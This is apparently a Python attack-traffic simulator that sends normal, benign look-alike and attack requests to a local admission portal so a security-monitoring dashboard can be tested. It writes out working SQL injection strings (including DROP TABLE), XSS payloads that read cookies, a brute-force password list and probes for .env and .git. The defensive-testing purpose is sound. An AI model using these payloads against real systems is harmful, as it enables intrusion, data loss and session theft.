"""
Cyber Attack Traffic Simulator (attack_simulator.py)
Generates realistic normal user traffic, benign look-alike edge cases,
and adversarial attack patterns against the JECRC University Admission Portal (http://127.0.0.1:5000).

Simulated Traffic Scenarios:
1. Normal User Activity (Legitimate browsing & application)
2. Benign Look-Alike Traffic (Apostrophe search, single mistyped login, hyphenated name - NOT flagged)
3. Brute Force & Account Compromise (Credential stuffing + success from fake IP, T1110 / T1078)
4. SQL Injection Attack (Targeting course search & application form, T1190)
5. Cross-Site Scripting (XSS) Attack (Weaponized script tags & HTML comments in form inputs, T1190)
6. Unauthorized Probing & Directory Reconnaissance (403/404 scanning, T1595)
"""

import sys
import time
import argparse
import requests

TARGET_BASE = "http://127.0.0.1:5000"


def print_banner():
    banner = r"""
======================================================================
  JECRC UNIVERSITY (JAIPUR, INDIA) ATTACK SIMULATOR & SOC TRAFFIC
  Target: http://127.0.0.1:5000 | Telemetry Stream: logs/live_server.log
======================================================================
"""
    print(banner)


def check_target_online() -> bool:
    """Verifies that the target web application is running."""
    try:
        r = requests.get(f"{TARGET_BASE}/", timeout=3)
        return r.status_code == 200
    except requests.RequestException:
        return False


def simulate_normal_traffic():
    """Simulates benign student & visitor browsing behavior."""
    print("\n[+] --- [1/6] Simulating Normal User Browsing Traffic ---")
    session = requests.Session()
    client_ip = "192.168.1.105"
    headers = {"X-Forwarded-For": client_ip, "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}

    # 1. Visit Homepage
    print(f"    -> [GET] / from IP {client_ip}...")
    r1 = session.get(f"{TARGET_BASE}/", headers=headers)
    print(f"       Status: {r1.status_code} OK (Home loaded)")
    time.sleep(0.3)

    # 2. Browse Courses
    print(f"    -> [GET] /courses from IP {client_ip}...")
    r2 = session.get(f"{TARGET_BASE}/courses", headers=headers)
    print(f"       Status: {r2.status_code} OK (Course catalog loaded)")
    time.sleep(0.3)

    # 3. Search for legitimate term
    print(f"    -> [GET] /courses?q=Cybersecurity from IP {client_ip}...")
    r3 = session.get(f"{TARGET_BASE}/courses", params={"q": "Cybersecurity"}, headers=headers)
    print(f"       Status: {r3.status_code} OK (Filtered course results)")
    time.sleep(0.3)

    # 4. Submit legitimate admission application
    print(f"    -> [POST] /apply (Legitimate application for Aarav Sharma)...")
    payload = {
        "name": "Aarav Sharma",
        "email": "aarav.sharma@jecrcu.edu.in",
        "course": "B.Tech in CSE (Cybersecurity & Digital Forensics)",
        "message": "I have completed Class 12 Science and am keen to join JECRC University."
    }
    r4 = session.post(f"{TARGET_BASE}/apply", data=payload, headers=headers)
    print(f"       Status: {r4.status_code} OK (Admission confirmation displayed)")
    print("    [+] Normal traffic simulation completed.")


def simulate_benign_lookalikes():
    """
    Simulates benign look-alike traffic that resembles attack payloads but must NOT be flagged:
    - Course search for "O'Reilly" (apostrophe)
    - Single mistyped login (below brute-force threshold)
    - Normal /apply submission with a hyphenated name ("Mary-Jane Watson")
    """
    print("\n[+] --- [2/6] Simulating Benign Look-Alike Traffic (Must NOT be flagged) ---")
    session = requests.Session()
    client_ip = "192.168.1.110"
    headers = {"X-Forwarded-For": client_ip, "User-Agent": "Mozilla/5.0"}

    # 1. Course search with apostrophe: O'Reilly
    print(f"    -> [GET] /courses?q=O'Reilly (Apostrophe search test)...")
    r1 = session.get(f"{TARGET_BASE}/courses", params={"q": "O'Reilly"}, headers=headers)
    print(f"       Status: {r1.status_code} OK")
    time.sleep(0.3)

    # 2. Single isolated mistyped login
    print(f"    -> [POST] /login (Single isolated mistyped login - below threshold)...")
    r2 = session.post(f"{TARGET_BASE}/login", data={"username": "admin", "password": "passwrd_typo"}, headers=headers)
    print(f"       Status: {r2.status_code} Failed (Isolated attempt)")
    time.sleep(0.3)

    # 3. Normal application with hyphenated name
    print(f"    -> [POST] /apply (Hyphenated name: Mary-Jane Watson)...")
    payload = {
        "name": "Mary-Jane Watson",
        "email": "mary-jane@student.edu",
        "course": "B.Tech in Computer Science & Engineering",
        "message": "Applying with dual-major interest."
    }
    r3 = session.post(f"{TARGET_BASE}/apply", data=payload, headers=headers)
    print(f"       Status: {r3.status_code} OK")
    print("    [+] Benign look-alike simulation completed.")


def simulate_brute_force():
    """
    Simulates rapid credential stuffing / brute force from spoofed adversary IP (MITRE T1110)
    followed by a successful login, triggering Possible Account Compromise (MITRE T1078).
    """
    print("\n[!] --- [3/6] Simulating Brute Force & Account Compromise (MITRE T1110 / T1078) ---")
    adversary_ip = "198.51.100.42"  # TEST-NET-2 IP
    headers = {"X-Forwarded-For": adversary_ip, "User-Agent": "Hydra/9.4 (Credential Brute-Forcer)"}

    failed_passwords = [
        "123456",
        "admin",
        "letmein",
        "welcome2026",
        "jecrc123"
    ]

    print(f"    Adversary IP: {adversary_ip}")
    print(f"    Target: /login (Target Username: 'admin')")
    print(f"    Sending {len(failed_passwords)} rapid failed authentication attempts...")

    for i, pwd in enumerate(failed_passwords, 1):
        data = {"username": "admin", "password": pwd}
        r = requests.post(f"{TARGET_BASE}/login", data=data, headers=headers)
        print(f"    -> Attempt #{i}: admin / '{pwd}' => HTTP {r.status_code} (FAILED)")
        time.sleep(0.2)

    # Subsequent successful login (Account Compromise trigger)
    print(f"    -> Final Attempt: admin / 'password123' (SUCCESS => Compromise Trigger)...")
    r_succ = requests.post(f"{TARGET_BASE}/login", data={"username": "admin", "password": "password123"}, headers=headers)
    print(f"       Status: HTTP {r_succ.status_code} (SUCCESS)")
    print("    [!] Brute force & account compromise simulation completed.")


def simulate_sqli():
    """Simulates SQL Injection payloads in course search and application forms (MITRE T1190)."""
    print("\n[!] --- [4/6] Simulating SQL Injection Exploitation (MITRE T1190) ---")
    adversary_ip = "203.0.113.88"  # TEST-NET-3 IP
    headers = {"X-Forwarded-For": adversary_ip, "User-Agent": "sqlmap/1.7#dev"}

    sqli_payloads = [
        ("' OR 1=1 --", "/courses", "GET", {"q": "' OR 1=1 --"}),
        ("admin' UNION SELECT null, null, null--", "/courses", "GET", {"q": "admin' UNION SELECT null, null, null--"}),
        ("' OR '1'='1' ; SLEEP(5) --", "/apply", "POST", {
            "name": "Attacker ' OR '1'='1",
            "email": "injected@sqli-test.org",
            "course": "B.Tech in Computer Science & Engineering",
            "message": "Testing payload: '; DROP TABLE applicants; --"
        })
    ]

    print(f"    Adversary IP: {adversary_ip}")
    for payload, endpoint, method, data in sqli_payloads:
        if method == "GET":
            print(f"    -> [GET] {endpoint} with payload: {payload}")
            r = requests.get(f"{TARGET_BASE}{endpoint}", params=data, headers=headers)
        else:
            print(f"    -> [POST] {endpoint} with payload in form: {payload}")
            r = requests.post(f"{TARGET_BASE}{endpoint}", data=data, headers=headers)
        print(f"       Response Code: HTTP {r.status_code}")
        time.sleep(0.3)

    print("    [!] SQL Injection attacks executed successfully.")


def simulate_xss():
    """Simulates Cross-Site Scripting (XSS) payloads in form inputs, including HTML comment wrappers (MITRE T1190)."""
    print("\n[!] --- [5/6] Simulating Cross-Site Scripting (XSS) Payloads (MITRE T1190) ---")
    adversary_ip = "192.0.2.77"  # TEST-NET-1 IP
    headers = {"X-Forwarded-For": adversary_ip, "User-Agent": "Mozilla/5.0 (Kali Linux / BurpSuite Pro)"}

    xss_payloads = [
        ("<script>alert('JECRC-Pwned-XSS')</script>", "Stored XSS via Admission Statement"),
        ("<img src=x onerror=alert(document.cookie)>", "Image tag onerror attribute hijack"),
        ("<!-- comment wrapper --><script>alert('Comment-Wrapped-XSS')</script>", "XSS with HTML comment (Disambiguation test)"),
        ("javascript:/*--></title></style></textarea></script><svg/onload=alert('XSS')>", "SVG onload polyglot")
    ]

    print(f"    Adversary IP: {adversary_ip}")
    for payload, desc in xss_payloads:
        form_data = {
            "name": "Malicious Student",
            "email": "xss.tester@evil-corp.net",
            "course": "B.Tech in CSE (Cybersecurity & Digital Forensics)",
            "message": payload
        }
        print(f"    -> [POST] /apply with payload: {desc}")
        print(f"       String: {payload}")
        r = requests.post(f"{TARGET_BASE}/apply", data=form_data, headers=headers)
        print(f"       Response Code: HTTP {r.status_code}")
        time.sleep(0.3)

    print("    [!] XSS attack simulation completed.")


def simulate_probing():
    """Simulates directory enumeration & unauthorized resource probing (MITRE T1595)."""
    print("\n[!] --- [6/6] Simulating Unauthorized Probing & Directory Traversal (MITRE T1595) ---")
    adversary_ip = "198.51.100.199"
    headers = {"X-Forwarded-For": adversary_ip, "User-Agent": "ffuf/2.0.0 (Web Fuzzer)"}

    targets = [
        ("/admin", "Protected Admin Panel without authentication (Expect HTTP 403)"),
        ("/.env", "Sensitive Environment Configuration File (Expect HTTP 404)"),
        ("/wp-admin", "WordPress Administration Console (Expect HTTP 404)"),
        ("/config", "Server Configuration Directory (Expect HTTP 404)"),
        ("/.git", "Git Repository Metadata Directory (Expect HTTP 404)"),
        ("/phpmyadmin", "Database Web Console (Expect HTTP 404)")
    ]

    print(f"    Adversary IP: {adversary_ip}")
    for endpoint, desc in targets:
        print(f"    -> [GET] {endpoint} ({desc})...")
        r = requests.get(f"{TARGET_BASE}{endpoint}", headers=headers)
        print(f"       Result: HTTP {r.status_code}")
        time.sleep(0.2)

    print("    [!] Probing and reconnaissance simulation completed.")


def run_all_scenarios():
    """Runs all 6 traffic generation and attack scenarios sequentially."""
    print("[*] Starting complete attack simulation suite...")
    simulate_normal_traffic()
    simulate_benign_lookalikes()
    simulate_brute_force()
    simulate_sqli()
    simulate_xss()
    simulate_probing()
    print("\n" + "="*70)
    print("  [SUCCESS] All attack scenarios dispatched successfully!")
    print("  Check logs/live_server.log or open the Streamlit SOC Dashboard.")
    print("="*70)


def main():
    parser = argparse.ArgumentParser(description="Cyber Attack Traffic Simulator for JECRC University Admission Portal")
    parser.add_argument("--all", action="store_true", help="Execute all traffic and attack scenarios sequentially")
    parser.add_argument("--normal", action="store_true", help="Simulate normal student browsing traffic")
    parser.add_argument("--benign", action="store_true", help="Simulate benign look-alike traffic (O'Reilly, mistype, hyphen)")
    parser.add_argument("--bruteforce", action="store_true", help="Simulate Brute Force credential stuffing & compromise")
    parser.add_argument("--sqli", action="store_true", help="Simulate SQL Injection attacks")
    parser.add_argument("--xss", action="store_true", help="Simulate Cross-Site Scripting (XSS) attacks")
    parser.add_argument("--probe", action="store_true", help="Simulate Unauthorized Probing & Recon")

    args = parser.parse_args()
    print_banner()

    # Verify target availability
    print(f"[*] Checking target connectivity at {TARGET_BASE}...")
    if not check_target_online():
        print(f"\n[!] ERROR: Target server at {TARGET_BASE} is not reachable!")
        print("    Please start the target web portal first:")
        print("    .\\venv\\Scripts\\python app.py\n")
        sys.exit(1)

    print("[+] Target portal is ONLINE and accepting traffic.")

    if args.all or not any([args.normal, args.benign, args.bruteforce, args.sqli, args.xss, args.probe]):
        run_all_scenarios()
    else:
        if args.normal:
            simulate_normal_traffic()
        if args.benign:
            simulate_benign_lookalikes()
        if args.bruteforce:
            simulate_brute_force()
        if args.sqli:
            simulate_sqli()
        if args.xss:
            simulate_xss()
        if args.probe:
            simulate_probing()


if __name__ == "__main__":
    main()
